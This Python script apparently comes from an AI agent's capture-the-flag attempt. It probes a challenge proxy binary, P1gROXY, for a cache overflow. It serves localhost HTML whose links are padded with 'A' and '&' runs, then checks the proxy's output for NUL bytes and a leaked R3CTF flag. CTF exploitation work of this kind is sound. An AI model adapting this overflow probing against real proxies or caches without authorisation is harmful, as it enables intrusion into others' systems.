#!/usr/bin/env python3
from __future__ import annotations

import os
import re
import socket
import subprocess
import threading
import time
from pathlib import Path


ROOT = Path("/work")
ATT = ROOT / "solve" / "attempt-codex-03"
PROXY = ROOT / "solve" / "attempt-codex-02" / "src" / "services" / "proxy" / "bin" / "P1gROXY"
OUT = ATT / "cache_overflow_release"
LOG = ATT / "cache_overflow_release.log"


CASES = [
    (0, 1), (1, 1), (1, 3), (2, 2), (3, 1), (3, 3), (4, 3),
    (7, 2), (8, 2), (12, 1), (16, 1), (24, 1), (48, 1),
]


def response_for(port: int, pad: int, amps: int) -> bytes:
    path = b"/" + b"A" * pad + b"&" * amps + b"/REL_MARKER"
    body = f'<html><a href="http://127.0.0.1:{port}'.encode() + path + b'">x</a><p>END_MARKER</p></html>'
    return (
        b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nCache-Control: public\r\n"
        + b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body
    )


def serve_once(port: int, resp: bytes) -> threading.Thread:
    def run() -> None:
        with socket.socket() as s:
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind(("127.0.0.1", port))
            s.listen(1)
            conn, _ = s.accept()
            with conn:
                conn.recv(8192)
                conn.sendall(resp)
                time.sleep(0.05)
    t = threading.Thread(target=run, daemon=True)
    t.start()
    return t


def fetch(port: int) -> bytes:
    data = bytearray()
    with socket.create_connection(("127.0.0.1", port), timeout=2) as s:
        s.settimeout(2)
        s.sendall(b"GET /overflow HTTP/1.1\r\nHost: edge.local\r\nAccept: text/html\r\nConnection: close\r\n\r\n")
        while True:
            try:
                chunk = s.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
    return bytes(data)


def one(idx: int, pad: int, amps: int) -> str:
    backend_port = 25100 + idx
    proxy_port = 26100 + idx
    serve_once(backend_port, response_for(backend_port, pad, amps))
    env = os.environ.copy()
    env.update({
        "P1GROXY_LISTEN_HOST": "127.0.0.1",
        "P1GROXY_LISTEN_PORT": str(proxy_port),
        "P1GROXY_UPSTREAM_HOST": "127.0.0.1",
        "P1GROXY_UPSTREAM_PORT": str(backend_port),
        "P1GROXY_SOCKET_TIMEOUT_SECONDS": "2",
    })
    proc = subprocess.Popen([str(PROXY)], cwd=ATT, env=env, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
    time.sleep(0.2)
    try:
        try:
            resp = fetch(proxy_port)
        except Exception as e:
            resp = f"CLIENT_ERROR {type(e).__name__}: {e}".encode()
        time.sleep(0.15)
    finally:
        rc = proc.poll()
        if rc is None:
            proc.terminate()
            try:
                proc.wait(timeout=1)
            except subprocess.TimeoutExpired:
                proc.kill()
        log = proc.stdout.read() if proc.stdout else b""
    d = OUT / f"{idx:03d}_pad{pad}_amps{amps}"
    d.mkdir(parents=True, exist_ok=True)
    (d / "client.bin").write_bytes(resp)
    (d / "proxy.log").write_bytes(log)
    first = resp.split(b"\r\n", 1)[0].decode("latin1", "replace")
    href = re.search(br'href="([^"]*)"', resp, re.S)
    href_sample = href.group(1)[:80] if href else b""
    flaggy = b"R3CTF{" in resp or b"r3ctf{" in resp or b"R3CTF{" in log
    has_nul = b"\x00" in resp
    return f"idx={idx:03d} pad={pad} amps={amps} rc={rc} first={first!r} nul={has_nul} flaggy={flaggy} href={href_sample!r} resp_len={len(resp)} log_len={len(log)}"


def main() -> int:
    OUT.mkdir(parents=True, exist_ok=True)
    lines = []
    for idx, (pad, amps) in enumerate(CASES):
        lines.append(one(idx, pad, amps))
    LOG.write_text("\n".join(lines) + "\n")
    print(LOG.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
